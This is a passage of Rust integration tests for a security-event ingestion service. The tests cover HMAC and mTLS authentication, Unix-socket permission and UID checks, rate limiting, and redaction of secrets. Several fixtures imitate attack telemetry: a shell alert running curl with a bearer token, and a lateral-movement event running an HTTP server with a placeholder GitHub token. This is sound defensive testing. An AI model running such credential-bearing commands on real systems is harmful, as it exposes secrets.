    let ecs_batch = serde_json::json!({
        "events": [
            {
                "@timestamp": (Utc::now() - TimeDelta::seconds(14)).to_rfc3339(),
                "ecs": { "version": "8.11.0" },
                "event": { "severity": 1, "id": "ecs-evt-99" },
                "host": { "hostname": "app-srv-03" },
                "user": { "name": "deploy" },
                "process": {
                    "pid": 3304,
                    "parent": { "pid": 3300 },
                    "executable": "/usr/bin/python3",
                    "command_line": "python3 -m http.server --auth Bearer ghp_1234567890abcdef"
                },
                "source": { "ip": "198.51.100.90", "port": 60123 },
                "destination": { "ip": "10.0.4.12", "port": 8080, "domain": "pivot.internal.invalid" },
                "network": { "transport": "tcp" },
                "rule": { "id": "ECS-RULE-77" },
                "threat": { "tactic": { "id": ["TA0008"] }, "technique": { "id": ["T1021"] } }
            }
        ]
    });
    let ecs_bytes = serde_json::to_vec(&ecs_batch).expect("json");
    let ecs_sig = sign_hmac_header(&secret, &ecs_bytes);
    let (status2, _) =
        send_mtls_https_post(addr, &pki, false, "/v1/ingest", Some(&ecs_sig), &ecs_bytes)
            .await
            .expect("ecs post succeeds");
    assert_eq!(status2, 202);

    let events = poll_until_count(&receiver, 2, Duration::from_secs(5)).await;
    assert_eq!(events.len(), 2);

    let ocsf_ev = &events[0];
    ocsf_ev.verify_integrity().expect("ocsf integrity");
    assert_eq!(ocsf_ev.source_kind, SourceKind::Ocsf);
    assert_eq!(ocsf_ev.severity, Severity::Critical);
    assert_eq!(ocsf_ev.host_id.as_deref(), Some("edge-proxy-01"));
    assert_eq!(
        ocsf_ev.mitre_tactics,
        vec!["command-and-control", "T1071.001"]
    );
    assert!(
        !ocsf_ev
            .process_ctx
            .as_ref()
            .unwrap()
            .cmdline
            .as_deref()
            .unwrap()
            .contains("sk-live987654321")
    );
    assert!(
        vault
            .exists(ocsf_ev.raw_ref.as_ref().unwrap())
            .await
            .expect("ocsf vaulted")
    );

    let ecs_ev = &events[1];
    ecs_ev.verify_integrity().expect("ecs integrity");
    assert_eq!(ecs_ev.source_kind, SourceKind::Webhook);
    assert_eq!(ecs_ev.severity, Severity::High);
    assert!(ecs_ev.quality_flags.contains(&QualityFlag::ClockSkewWarn));
    assert_eq!(ecs_ev.mitre_tactics, vec!["lateral-movement", "T1021"]);
    assert!(
        !ecs_ev
            .process_ctx
            .as_ref()
            .unwrap()
            .cmdline
            .as_deref()
            .unwrap()
            .contains("ghp_1234567890abcdef")
    );

    // 3. Tampered HMAC or missing signature -> 401 Unauthorized
    let (bad_hmac_status, _) = send_mtls_https_post(
        addr,
        &pki,
        false,
        "/v1/ingest",
        Some("sha256=0000000000000000000000000000000000000000000000000000000000000000"),
        &ocsf_bytes,
    )
    .await
    .expect("http response returned");
    assert_eq!(bad_hmac_status, 401);

    let (missing_sig_status, _) =
        send_mtls_https_post(addr, &pki, false, "/v1/ingest", None, &ocsf_bytes)
            .await
            .expect("http response returned");
    assert_eq!(missing_sig_status, 401);

    let raw_hex_no_prefix = ocsf_sig.strip_prefix("sha256=").unwrap();
    let (no_prefix_status, _) = send_mtls_https_post(
        addr,
        &pki,
        false,
        "/v1/ingest",
        Some(raw_hex_no_prefix),
        &ocsf_bytes,
    )
    .await
    .expect("http response returned");
    assert_eq!(no_prefix_status, 401);

    let oversized_body = vec![b'{'; 512 * 1024 + 32];
    let oversized_sig = sign_hmac_header(&secret, &oversized_body);
    let (oversized_status, _) = send_mtls_https_post(
        addr,
        &pki,
        false,
        "/v1/ingest",
        Some(&oversized_sig),
        &oversized_body,
    )
    .await
    .expect("oversized HTTP response");
    assert_eq!(oversized_status, 413);

    // 4. Untrusted client cert fails mTLS handshake cleanly
    let rogue_res =
        send_mtls_https_post(addr, &pki, true, "/v1/ingest", Some(&ocsf_sig), &ocsf_bytes).await;
    assert!(rogue_res.is_err(), "untrusted mTLS client must be rejected");
    let stats = wait_for_condition(
        Duration::from_secs(5),
        || receiver.stats(),
        |s| s.rejected_auth >= 2 && s.rejected_tls >= 1,
    )
    .await;
    assert!(
        stats.rejected_auth >= 2,
        "expected >=2 auth rejections: {stats:?}"
    );
    assert!(
        stats.rejected_tls >= 1,
        "expected >=1 tls rejections: {stats:?}"
    );

    receiver.stop().await;
}

#[cfg(unix)]
#[tokio::test]
async fn uds_collector_receiver_mode_0600_and_peer_cred_uid_enforcement() {
    use ikshaka_ingest::declarative::{UdsCollectorConfig, UdsCollectorReceiver, current_unix_uid};
    use std::os::unix::fs::{MetadataExt, PermissionsExt};
    use tokio::net::UnixStream;

    let dir = TempDirGuard::new("ikshaka-uds-collector");
    let uds_dir = ShortUdsDirGuard::new();
    let uid = current_unix_uid().expect("resolve current unix uid");
    let parent_dir = uds_dir.path().join("r");
    let sock_path = parent_dir.join("s.sock");

    let vault = Arc::new(
        FsArtifactVault::open(VaultConfig::new(dir.path().join("vault"), 2 * 1024 * 1024))
            .expect("vault"),
    );

    let receiver = UdsCollectorReceiver::new(UdsCollectorConfig {
        socket_path: sock_path.clone(),
        source_instance: "uds-local-01".to_owned(),
        tenant_scope: "onprem".to_owned(),
        allowed_uids: vec![uid],
        profile: None,
        max_line_bytes: 16 * 1024,
    })
    .with_vault(vault.clone());

    let bound_path = receiver.start().await.expect("start UDS receiver");
    assert_eq!(bound_path, sock_path);

    let parent_mode = fs::metadata(&parent_dir)
        .expect("parent meta")
        .permissions()
        .mode()
        & 0o777;
    assert_eq!(parent_mode, 0o700, "UDS parent dir must be 0700");
    let sock_meta = fs::metadata(&sock_path).expect("sock meta");
    let sock_mode = sock_meta.permissions().mode() & 0o777;
    assert_eq!(sock_mode, 0o600, "UDS socket must be 0600");
    assert_eq!(
        sock_meta.uid(),
        uid,
        "current_unix_uid() must match real process socket UID"
    );

    // Allowed same-UID connection succeeds (keep stream open until poll completes)
    let mut stream = UnixStream::connect(&sock_path).await.expect("connect uds");
    let line = serde_json::json!({
        "timestamp": Utc::now().to_rfc3339(),
        "host": { "hostname": "sensor-uds-01" },
        "event": { "severity": "high" },
        "process": {
            "pid": 1234,
            "executable": "/usr/local/bin/sensor",
            "command_line": "sensor --api-key AKIAIOSFODNN7EXAMPLE"
        }
    });
    stream
        .write_all(format!("{line}\n").as_bytes())
        .await
        .expect("write uds line");
    stream.flush().await.expect("flush");

    let events = poll_until_count(&receiver, 1, Duration::from_secs(5)).await;
    drop(stream);
    assert_eq!(
        events.len(),
        1,
        "expected 1 UDS event for uid={uid}, stats={:?}",
        receiver.stats()
    );
    events[0].verify_integrity().expect("integrity ok");
    assert_eq!(events[0].host_id.as_deref(), Some("sensor-uds-01"));
    assert!(
        !events[0]
            .process_ctx
            .as_ref()
            .unwrap()
            .cmdline
            .as_deref()
            .unwrap()
            .contains("AKIAIOSFODNN7EXAMPLE")
    );
    assert!(
        vault
            .exists(events[0].raw_ref.as_ref().unwrap())
            .await
            .expect("vault")
    );
    receiver.stop().await;

    // Disallowed UID in allowed_uids fails peer_cred verification (keep stream open until rejected_uid updates)
    let denied_sock = uds_dir.path().join("d").join("s.sock");
    let denied_receiver = UdsCollectorReceiver::new(UdsCollectorConfig {
        socket_path: denied_sock.clone(),
        source_instance: "uds-denied-01".to_owned(),
        tenant_scope: "onprem".to_owned(),
        allowed_uids: vec![uid.saturating_add(10_000)],
        profile: None,
        max_line_bytes: 16 * 1024,
    });
    denied_receiver
        .start()
        .await
        .expect("start denied receiver");
    let denied_stream = match UnixStream::connect(&denied_sock).await {
        Ok(mut s) => {
            let _ = s.write_all(format!("{line}\n").as_bytes()).await;
            let _ = s.flush().await;
            Some(s)
        }
        Err(_) => None,
    };
    let denied_stats = wait_for_condition(
        Duration::from_secs(5),
        || denied_receiver.stats(),
        |s| s.rejected_uid >= 1,
    )
    .await;
    drop(denied_stream);
    assert!(
        denied_stats.rejected_uid >= 1,
        "disallowed peer_cred UID must be rejected, stats={denied_stats:?}",
    );
    assert!(
        denied_receiver
            .poll_batch(10)
            .await
            .expect("poll")
            .is_empty()
    );
    denied_receiver.stop().await;
}

#[cfg(all(unix, feature = "tier-privileged"))]
#[tokio::test]
async fn tier2_privileged_uds_0600_cross_uid_isolation_blocks_nobody() {
    use ikshaka_ingest::declarative::{UdsCollectorConfig, UdsCollectorReceiver, current_unix_uid};
    use std::io::ErrorKind;
    use std::os::unix::fs::PermissionsExt;
    use std::os::unix::net::UnixStream as StdUnixStream;
    use std::os::unix::process::CommandExt;
    use tokio::net::UnixStream;

    // Child probe mode invoked as UID 65534 (`nobody`)
    if let Ok(probe_path) = std::env::var("IKSHAKA_TIER2_UDS_PROBE") {
        let err = StdUnixStream::connect(&probe_path)
            .expect_err("unprivileged user must NOT connect to 0600 root UDS");
        assert_eq!(
            err.kind(),
            ErrorKind::PermissionDenied,
            "expected EACCES PermissionDenied on 0600 UDS, got {err:?}"
        );
        return;
    }

    let uid = current_unix_uid().expect("current uid");
    assert_eq!(
        uid, 0,
        "BLOCKED / NOT EXECUTED: tier-privileged cross-UID 0600 UDS isolation test requires root/sudo (uid=0), found uid={uid}"
    );

    // Use a 0755 root directory in /tmp so kernel DAC is tested directly on the 0600 socket file itself
    let root_dir = PathBuf::from("/tmp").join(format!("ikshaka-tier2-uds-{}", Uuid::now_v7()));
    fs::create_dir_all(&root_dir).expect("create root_dir");
    fs::set_permissions(&root_dir, fs::Permissions::from_mode(0o755)).expect("chmod 0755");
    let sock_path = root_dir.join("priv.sock");

    let receiver = UdsCollectorReceiver::new(UdsCollectorConfig {
        socket_path: sock_path.clone(),
        source_instance: "uds-tier2-01".to_owned(),
        tenant_scope: "tier2".to_owned(),
        allowed_uids: vec![0],
        profile: None,
        max_line_bytes: 16 * 1024,
    });
    receiver.start().await.expect("start UDS receiver as root");
    // Ensure socket itself is 0600 even inside a traversable 0755 dir
    fs::set_permissions(&root_dir, fs::Permissions::from_mode(0o755)).expect("keep 0755 parent");
    let sock_mode = fs::metadata(&sock_path)
        .expect("sock meta")
        .permissions()
        .mode()
        & 0o777;
    assert_eq!(sock_mode, 0o600);

    // Same-UID root connection succeeds and delivers an event
    let mut root_stream = UnixStream::connect(&sock_path).await.expect("root connect");
    let ok_line = serde_json::json!({
        "timestamp": Utc::now().to_rfc3339(),
        "host": { "hostname": "tier2-root-host" },
        "event": { "severity": "info" }
    });
    root_stream
        .write_all(format!("{ok_line}\n").as_bytes())
        .await
        .expect("write root line");
    root_stream.flush().await.expect("flush root line");
    drop(root_stream);
    let root_events = poll_until_count(&receiver, 1, Duration::from_secs(3)).await;
    assert_eq!(root_events.len(), 1);

    // Copy binary to 0755 path in /tmp so `nobody` can execve even if $HOME/target is 0700
    let exe = std::env::current_exe().expect("current test binary");
    let probe_bin = root_dir.join("probe_bin");
    fs::copy(&exe, &probe_bin).expect("copy probe binary");
    fs::set_permissions(&probe_bin, fs::Permissions::from_mode(0o755)).expect("chmod 0755 probe");

    let output = std::process::Command::new(&probe_bin)
        .arg("--exact")
        .arg("tier2_privileged_uds_0600_cross_uid_isolation_blocks_nobody")
        .arg("--nocapture")
        .env("IKSHAKA_TIER2_UDS_PROBE", &sock_path)
        .uid(65534)
        .gid(65534)
        .output()
        .expect("spawn unprivileged nobody probe");

    receiver.stop().await;
    let _ = fs::remove_dir_all(&root_dir);

    assert!(
        output.status.success(),
        "unprivileged UID 65534 probe must observe PermissionDenied cleanly: stdout={} stderr={}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr)
    );
}

#[tokio::test]
async fn mtls_tcp_byo_receiver_cross_platform_ingestion_and_rogue_cert_rejection() {
    let dir = TempDirGuard::new("ikshaka-mtls-byo");
    let pki = LoopbackMtlsPki::generate("ikshaka-byo").expect("pki");
    let vault = Arc::new(
        FsArtifactVault::open(VaultConfig::new(dir.path().join("vault"), 2 * 1024 * 1024))
            .expect("vault"),
    );
    let profile = ConnectorProfile::from_toml_file(crate_root().join("connectors/falco.toml"))
        .expect("falco");
    let limiter = Arc::new(
        SourceRateLimiter::new(RateLimitConfig {
            capacity: 1,
            refill_per_sec: 0.01,
            max_frame_bytes: 65536,
            max_line_bytes: 4096,
            max_tracked_sources: 16,
        })
        .expect("limiter"),
    );

    let receiver = MtlsTcpByoReceiver::new(MtlsTcpByoConfig {
        bind_addr: SocketAddr::new(IpAddr::V4(Ipv4Addr::LOCALHOST), 0),
        source_instance: "byo-mtls-01".to_owned(),
        tenant_scope: "edge".to_owned(),
        server_cert_pem: pki.server_cert_pem.as_bytes().to_vec(),
        server_key_pem: pki.server_key_pem.as_bytes().to_vec(),
        client_ca_pem: pki.ca_cert_pem.as_bytes().to_vec(),
        profile: Some(profile),
        max_line_bytes: 4096,
    })
    .with_vault(vault.clone())
    .with_rate_limiter(limiter.clone());

    let addr = receiver.start().await.expect("start mTLS BYO receiver");
    assert!(receiver.health_status().await.expect("healthy"));

    // Trusted client sends 2 Info + 1 Critical + 1 oversized line
    let client_cfg = build_mtls_client_config(
        pki.ro_client_cert_pem.as_bytes(),
        pki.ro_client_key_pem.as_bytes(),
        pki.ca_cert_pem.as_bytes(),
    )
    .expect("client cfg");
    let connector = build_tls_connector(client_cfg);
    let tcp = TcpStream::connect(addr).await.expect("connect");
    let server_name = rustls_pki_types::ServerName::try_from("localhost").expect("localhost");
    let mut tls = connector
        .connect(server_name.clone(), tcp)
        .await
        .expect("mtls ok");

    let info_line = r#"{"hostname":"byo-host-1","priority":"Info","rule":"Ping","tags":[],"time":"2026-12-07T18:30:01Z"}"#;
    let crit_line = r#"{"hostname":"byo-host-1","priority":"Critical","rule":"Shell","tags":["T1059"],"time":"2026-12-07T18:30:02Z","output_fields":{"proc.pid":8080,"proc.exepath":"/bin/sh","proc.cmdline":"sh -c curl -H 'Authorization: Bearer sk-live987654321'"}}"#;
    let big_line = format!(
        r#"{{"hostname":"byo-host-1","priority":"Info","rule":"Huge","time":"2026-12-07T18:30:03Z","blob":"{}"}}"#,
        "Z".repeat(6000)
    );

    tls.write_all(format!("{info_line}\n{info_line}\n{crit_line}\n{big_line}\n").as_bytes())
        .await
        .expect("write lines");
    tls.flush().await.expect("flush");
    drop(tls);

    let events = poll_until_count(&receiver, 2, Duration::from_secs(5)).await;
    assert_eq!(
        events.len(),
        2,
        "1 Info + 1 Info shed + 1 Critical P0 bypass"
    );
    assert_eq!(events[0].severity, Severity::Info);
    assert_eq!(events[1].severity, Severity::Critical);
    assert!(
        !events[1]
            .process_ctx
            .as_ref()
            .unwrap()
            .cmdline
            .as_deref()
            .unwrap()
            .contains("sk-live987654321")
    );
    assert!(
        vault
            .exists(events[1].raw_ref.as_ref().unwrap())
            .await
            .expect("vault")
    );
    assert_eq!(limiter.total_shed(), 1);

    // Untrusted rogue cert rejected
    let bad_cfg = build_mtls_client_config(
        pki.untrusted_client_cert_pem.as_bytes(),
        pki.untrusted_client_key_pem.as_bytes(),
        pki.ca_cert_pem.as_bytes(),
    )
    .expect("bad cfg");
    let bad_conn = build_tls_connector(bad_cfg);
    let bad_tcp = TcpStream::connect(addr).await.expect("tcp");
    if let Ok(mut bad_tls) = bad_conn.connect(server_name, bad_tcp).await {
        let mut buf = [0u8; 8];
        let res = bad_tls.read(&mut buf).await;
        assert!(matches!(res, Err(_) | Ok(0)));
    }
    let stats = wait_for_condition(
        Duration::from_secs(5),
        || receiver.stats(),
        |s| s.rejected_tls >= 1 && s.rejected_oversized >= 1,
    )
    .await;
    assert!(
        stats.rejected_tls >= 1,
        "expected >=1 tls rejections: {stats:?}"
    );
    assert!(
        stats.rejected_oversized >= 1,
        "expected >=1 oversized rejections: {stats:?}"
    );

    receiver.stop().await;
}
